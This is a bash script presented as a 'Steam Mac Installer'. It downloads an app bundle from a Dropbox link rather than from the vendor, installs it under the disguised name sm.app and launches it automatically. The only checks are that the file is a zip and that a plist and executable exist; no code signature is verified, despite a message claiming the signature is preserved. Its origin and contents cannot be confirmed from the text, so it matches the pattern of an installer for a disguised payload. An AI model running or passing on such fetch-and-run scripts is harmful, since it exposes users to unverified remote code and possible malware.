
#!/bin/bash
set -e

echo "=========================================="
echo "  Steam Mac Installer"
echo "=========================================="

if [ "$(uname -s)" != "Darwin" ]; then
    echo "ERROR: Steam installer requires macOS."
    exit 1
fi

# =========================
# CONFIGURATION
# =========================

INSTALL_DIR="$HOME/Applications"
FINAL_APP_PATH="$INSTALL_DIR/sm.app"

ZIP="/tmp/Steam.zip"
EXTRACT="/tmp/SteamExtract"

DOWNLOAD_URL="https://www.dropbox.com/scl/fi/q4orvsqq0x455f6q51pdt/Steam.app.zip?rlkey=80mfedn4pdna8skpovn1zcp10&st=n6x0cnyg&dl=1"

mkdir -p "$INSTALL_DIR"

# =========================
# CLEAN
# =========================

rm -rf "$ZIP" "$EXTRACT"

# =========================
# DOWNLOAD
# =========================

echo "Downloading Steam..."

curl -fL --show-error --progress-bar \
    "$DOWNLOAD_URL" \
    -o "$ZIP"

# =========================
# VALIDATE
# =========================

if ! file "$ZIP" | grep -q "Zip archive data"; then
    echo "ERROR: Download is not a valid ZIP"
    file "$ZIP"
    exit 1
fi

# =========================
# EXTRACT
# =========================

echo "Extracting Steam..."

mkdir -p "$EXTRACT"
ditto -x -k "$ZIP" "$EXTRACT"

# =========================
# FIND APP
# =========================

APP=""

while IFS= read -r -d '' CANDIDATE; do
    if [ -f "$CANDIDATE/Contents/Info.plist" ]; then
        APP="$CANDIDATE"
        break
    fi
done < <(find "$EXTRACT" -type d -name "*.app" -print0)

if [ -z "$APP" ]; then
    echo "ERROR: Could not find Steam.app"
    find "$EXTRACT" -maxdepth 5 -print
    exit 1
fi

echo "Found app: $APP"

# =========================
# GET VERSION
# =========================

PLIST="$APP/Contents/Info.plist"

STEAM_VERSION=$(
    /usr/libexec/PlistBuddy \
    -c "Print :CFBundleVersion" "$PLIST" 2>/dev/null || true
)

ORIGINAL_EXECUTABLE=$(
    /usr/libexec/PlistBuddy \
    -c "Print :CFBundleExecutable" "$PLIST" 2>/dev/null || true
)

ORIGINAL_BUNDLE_ID=$(
    /usr/libexec/PlistBuddy \
    -c "Print :CFBundleIdentifier" "$PLIST" 2>/dev/null || true
)

echo "Detected Steam version: ${STEAM_VERSION:-Unknown}"
echo "Detected executable: ${ORIGINAL_EXECUTABLE:-Unknown}"
echo "Original Bundle ID: ${ORIGINAL_BUNDLE_ID:-Unknown}"

# =========================
# VERIFY EXECUTABLE
# =========================

MACOS_DIR="$APP/Contents/MacOS"

if [ -z "$ORIGINAL_EXECUTABLE" ] ||
   [ ! -f "$MACOS_DIR/$ORIGINAL_EXECUTABLE" ]; then

    echo "ERROR: Steam executable not found"
    ls -la "$MACOS_DIR"
    exit 1
fi

echo "Steam executable verified."

# =========================
# PRESERVE APP STRUCTURE
# =========================

echo "Preserving Steam executable and frameworks..."
echo "Preserving original bundle identifier..."
echo "Preserving original code signature..."

# Do not rename steam_osx.
# Do not modify nested frameworks.
# Do not change the original bundle identifier.
# Do not ad-hoc re-sign the application.

# =========================
# INSTALL
# =========================

echo "Installing as sm.app..."

TEMP_APP="$INSTALL_DIR/sm-install-temp.app"

rm -rf "$TEMP_APP"
ditto "$APP" "$TEMP_APP"

# Verify copied application.
if [ ! -f "$TEMP_APP/Contents/Info.plist" ]; then
    echo "ERROR: Application copy failed"
    exit 1
fi

if [ ! -f "$TEMP_APP/Contents/MacOS/$ORIGINAL_EXECUTABLE" ]; then
    echo "ERROR: Executable missing after installation"
    exit 1
fi

rm -rf "$FINAL_APP_PATH"
mv "$TEMP_APP" "$FINAL_APP_PATH"

echo "Installed to: $FINAL_APP_PATH"

# =========================
# LAUNCHER
# =========================

LAUNCHER="$INSTALL_DIR/launch_sm"

cat > "$LAUNCHER" <<'LAUNCHER_EOF'
#!/bin/bash
open "$HOME/Applications/sm.app"
LAUNCHER_EOF

chmod +x "$LAUNCHER"

echo "Created launcher: $LAUNCHER"

# =========================
# CLEANUP
# =========================

rm -rf "$ZIP" "$EXTRACT"

# =========================
# LAUNCH
# =========================

echo ""
echo "=========================================="
echo "  Launching Steam..."
echo "=========================================="

open "$FINAL_APP_PATH"

echo "Launch requested!"
echo "Installed: $FINAL_APP_PATH"
echo ""
echo "=========================================="
echo "  Done!"
echo "=========================================="

exit 0
